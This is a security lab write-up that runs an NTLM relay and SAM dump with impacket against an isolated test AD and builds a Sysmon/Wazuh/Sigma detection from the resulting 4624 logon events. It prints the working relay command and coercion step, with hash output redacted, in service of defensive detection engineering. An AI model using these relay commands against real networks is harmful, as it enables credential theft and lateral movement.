# Detecting NTLM Relay → SAM Dump with Sysmon + Wazuh

**Detection module #1** — attack executed, telemetry observed, detection written and validated against live data in a self-built AD lab.

**Author:** cyberarber · **Date:** 2026-12-15 · **Stack:** VMware lab · Windows Server AD · Sysmon · Wazuh SIEM · impacket

---

## TL;DR

I ran a real **NTLM relay** against a member server, dumped its local SAM, watched the attack land in **Wazuh**, and wrote a portable **Sigma** rule that detects it. The relayed authentication surfaces as a `4624` Type-3 **NTLM** logon for a privileged account from an unexpected host — and that is exactly what the detection keys on.

---

## 1. Lab

| Host | Role | IP (isolated segment) | Note |
|---|---|---|---|
| DC01 | Domain Controller (`lab.local`) | 10.10.10.10 | SMB signing **required** |
| WS02 | Member server (Server 2022) | 10.10.10.30 | SMB signing **disabled** (legacy sim); relay target |
| KALI | Attacker | 10.10.10.5 | impacket, responder |
| WAZUH | SIEM (manager+indexer+dashboard) | 10.10.10.50 | dual-homed collector; Sysmon + Security channels |

All endpoints run **Sysmon** (SwiftOnSecurity config) and the **Wazuh agent**, forwarding the Windows Security log and `Microsoft-Windows-Sysmon/Operational` to the manager.

## 2. The attack (T1557.001 → T1550.002)

```
# On the attacker, relay any inbound auth to the signing-disabled member server:
impacket-ntlmrelayx -t smb://10.10.10.30 -smb2support --no-http-server

# Coerce a privileged auth toward the attacker (here: DC01's Administrator
# touching the attacker's SMB by IP, forcing NTLM instead of Kerberos):
#   C:\> dir \\10.10.10.5\x
```

Result — the relayed session is a local admin on WS02, so its SAM falls:

```
smb://LAB/ADMINISTRATOR@10.10.10.30 -> Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:<LM>:<NTLM-hash REDACTED>:::
Guest / DefaultAccount / WDAGUtilityAccount : <redacted>
-> Done dumping SAM hashes for host: 10.10.10.30
-> Stopping service RemoteRegistry

# NOTE: real hashes are intentionally redacted. Credential material is never
# published, even from a throwaway lab - a habit worth keeping everywhere.
```

**Why WS02 and not DC01:** DC01 requires SMB signing, so relaying to it fails (`STATUS_ACCESS_DENIED`). WS02 has signing disabled, so the relay succeeds. The single control *SMB signing* is the difference between "blocked" and "full local-account compromise" — the core lesson of the whole chain.

## 3. The telemetry Wazuh captured

`evidence/ws02-4624-relayed-logon.json` — the alert that fired on WS02:

| Field | Value | Meaning |
|---|---|---|
| EventID | `4624` | Successful logon |
| LogonType | `3` | Network |
| AuthenticationPackageName | `NTLM` | **Not Kerberos** — the tell |
| TargetUserName | `Administrator` | Privileged account |
| IpAddress | `10.10.10.5` | The **attacker**, not a domain controller |
| WorkstationName | `LAB-DC01` | Name asserted in the relayed NTLM blob |

Wazuh's built-in rule **92657** independently tagged this "possible pass-the-hash attack" (level 6) — good corroboration that the signal is real and meaningful.

> Note on what *didn't* alert: `secretsdump` read the SAM hive over the MS-RRP named pipe without a loggable `RemoteRegistry` service-state change on this host, so there was no service-install artifact to key on. The authentication event is the reliable signal here.

## 4. The detection

`sigma/ntlm_relay_privileged_network_logon.yml`

Core logic: **`4624` + LogonType 3 + NTLM + TargetUserName endswith `Administrator`**, minus an allow-list of hosts expected to perform privileged NTLM logons (DCs, sanctioned jump hosts) and local/anonymous noise.

Rationale: in a Kerberos-first AD, an administrative account authenticating to a member server over **NTLM** on a **network** logon is abnormal. Relaying and pass-the-hash both produce exactly this shape. Keying on the *protocol anomaly* (NTLM for an admin) rather than a hard-coded attacker IP keeps the rule general — it would catch the next relay from a different host, not just this one.

### Deploy / convert
Sigma is backend-agnostic. Convert to your SIEM with `sigma-cli`:
```
sigmac -t <backend> sigma/ntlm_relay_privileged_network_logon.yml
# e.g. elasticsearch, splunk; for Wazuh, map to a <rule> on field
# data.win.eventdata.authenticationPackageName + logonType + targetUserName,
# or layer on top of the built-in rule 92657.
```

## 5. Tuning / honest limitations

- **False positives:** legacy apps, backup agents, or scanners that use NTLM for admin accounts. Inventory them and add to the filter — that inventory *is* the hardening win.
- **Evasion:** an attacker who relays a *non-admin* account, or who has valid Kerberos, won't match. This rule is one layer; the real fix is architectural (enable SMB signing everywhere, disable NTLM where possible, restrict local-admin reuse).
- The `Administrator` match is name-based; rename/number admin accounts in a real environment and target by RID/SID where the pipeline allows.

## 6. What this demonstrates
Running a real attack, reading the resulting telemetry, and expressing a portable detection with an explicit false-positive model and an ATT&CK mapping — the end-to-end detection-engineering loop, not a copied rule.

**ATT&CK:** T1557.001 (LLMNR/NBT-NS Poisoning & SMB Relay) · T1550.002 (Pass-the-Hash) · T1003.002 (Security Account Manager)
